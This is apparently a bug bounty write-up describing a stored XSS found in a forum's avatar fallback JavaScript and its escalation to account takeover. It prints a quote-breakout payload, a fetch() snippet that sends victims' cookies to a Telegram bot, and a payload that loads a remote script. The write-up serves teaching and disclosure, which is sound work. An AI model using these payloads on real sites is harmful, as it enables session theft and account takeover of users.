> *In the name of Allah, the Most Gracious, the Most Merciful.*

In November, after completing all the PortSwigger labs, I returned to bug hunting and chose a self hosted program to test. It was a single domain, forum style platform. As I started hunting, I quickly realized the program was mature and well secured. At one point, I almost thought about giving up on it.

## Finding the Hidden Reflection

While testing account functionality for XSS, I tried injecting payloads into the profile name fields, but nothing worked. Instead of moving on immediately, I began reading the page source code to get ideas or at least understand how the frontend was structured.

That is when I noticed the user's first name was also being handled inside the profile avatar logic. When you create an account on that forum, the site generates and fetches an illustrative avatar, and if the image fails to load, it falls back to displaying the user's first name. When I updated my first name, the value updated inside that avatar container as well.

I tested several custom XSS payloads, but none of them executed. Since the fallback behavior was controlled dynamically, I pulled the JavaScript files tied to that specific `div` to see how the name was actually being processed:

```
// Avatar fallback logic inside the JS bundle
const fallbackScript = "renderAvatarFallback('" + user.firstName + "')";
```

Seeing how the value was placed inside a single quoted string in JavaScript, I used AI to help generate payloads tailored to that context, and this one worked by breaking out of the quote:

```
x';document.title='MyXSS';//
```

It was definitely a **Stored XSS**.

## Escalating to Account Takeover

To demonstrate real impact, I decided to escalate the severity. I wrote a small JavaScript payload to exfiltrate `document.cookie` using a Telegram bot:

```
fetch("https://api.telegram.org/bot<BOT_TOKEN>/sendMessage", {
  method: "POST",
  headers: { "Content-Type": "application/json" },
  body: JSON.stringify({
    chat_id: "<CHAT_ID>",
    text: document.cookie
  })
});
```

Because the first name field had a character limit, I hosted the payload script on my GitHub and loaded it externally using this shortened payload:

```
x';document.write('<script src="//PAYLOAD_URL/x.js"></script>');//
```

To verify it end to end, I opened the profile from a second test account, and bingo, the victim's session cookies landed right inside my Telegram listener.

I reported the vulnerability with all the necessary evidence, and it was later closed as a duplicate.

## The Takeaway

Even when a target feels hardened and standard inputs seem properly filtered, **always inspect where your input gets reused across the DOM and JavaScript**. A single unescaped reflection inside an error or fallback handler can still open the door to Stored XSS. Getting a duplicate on a mature program is frustrating, but it also proves your methodology is sharp enough to find real, high impact bugs.

***

*By Rαqιη Αλ Αѕʀααʀ*

